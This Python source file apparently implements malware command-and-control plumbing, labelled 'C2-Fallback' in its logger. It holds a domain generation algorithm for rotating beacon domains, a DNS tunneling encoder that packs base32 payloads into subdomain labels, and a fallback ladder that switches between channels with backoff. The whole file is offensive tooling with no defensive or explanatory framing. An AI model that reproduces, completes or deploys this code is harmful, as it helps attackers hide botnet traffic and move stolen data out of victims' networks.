import os
import time
import random
import hashlib
import hmac
import base64
import struct
import socket
import logging
from dataclasses import dataclass
from typing import Optional, Callable

logger = logging.getLogger("C2-Fallback")


def dga_domains(seed: bytes, date_str: str, count: int = 32,
                tld: str = "com") -> list:
    domains = []
    for i in range(count):
        digest = hmac.new(seed, f"{date_str}:{i}".encode(),
                          hashlib.sha256).hexdigest()
        domains.append(f"{digest[:16]}.{tld}")
    return domains


class DNSChannel:
    MAX_LABEL = 63

    def __init__(self, resolver: str, domain: str, psk: bytes):
        self.resolver = resolver
        self.domain = domain
        self.psk = psk

    def encode(self, payload: bytes) -> list:
        encoded = base64.b32encode(payload).decode().rstrip("=").lower()
        queries = []
        chunk_size = self.MAX_LABEL - 8
        for i in range(0, len(encoded), chunk_size):
            chunk = encoded[i:i + chunk_size]
            seq = f"{i // chunk_size:04x}"
            queries.append(f"{seq}{chunk}.{self.domain}")
        return queries


class FallbackLadder:
    def __init__(self):
        self.channels: list = []
        self.health: dict = {}

    def add(self, name: str, sender: Callable) -> None:
        self.channels.append((name, sender))
        self.health[name] = {"failures": 0, "backoff_until": 0.0}

    def send(self, payload: bytes) -> Optional[bytes]:
        now = time.time()
        for name, sender in self.channels:
            h = self.health[name]
            if now < h["backoff_until"]:
                continue
            try:
                result = sender(payload)
                if result is not None:
                    h["failures"] = 0
                    return result
                h["failures"] += 1
                h["backoff_until"] = now + min(300, 2 ** h["failures"])
            except Exception as e:
                logger.warning("channel %s failed: %s", name, e)
                h["failures"] += 1
                h["backoff_until"] = now + min(300, 2 ** h["failures"])
        return None
